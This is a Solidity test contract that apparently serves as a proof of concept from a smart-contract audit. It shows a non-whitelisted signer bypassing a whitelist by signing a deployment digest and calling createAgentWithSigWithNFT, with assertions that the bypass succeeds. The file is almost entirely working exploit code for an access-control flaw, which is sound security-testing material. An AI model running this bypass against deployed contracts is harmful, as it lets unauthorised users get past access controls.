// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L03_r1 is ExhibitHarness {
    MockERC721 internal nft;
    uint256 internal constant PK = 0xA11CE;
    address internal signer;

    function exploit() internal override {
        _impact("token_decimals", 18);

        signer = vm.addr(PK);
        nft = new MockERC721();
        nft.mint(signer, 1);

        // Admin configures the NFT contract used by the NFT agent path.
        blueprint.setNFTContractAddress(address(nft));

        // The signer is not whitelisted.
        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        bytes32 pid = keccak256("whitelist-bypass-sig-nft");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            prop,
            address(0),
            url,
            sig,
            1
        );

        _attacker(signer);
        bool ok = _bypass("nonWhitelistedSigWithNFT", address(blueprint), data);
        assertTrue(ok, "signature-path whitelist bypass failed");

        // Agent/deployment request was created for the non-whitelisted signer.
        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != bytes32(0),
            "agent was not created for non-whitelisted signer"
        );
        assertFalse(blueprint.isWhitelistUser(signer), "signer should still not be whitelisted");
    }
}
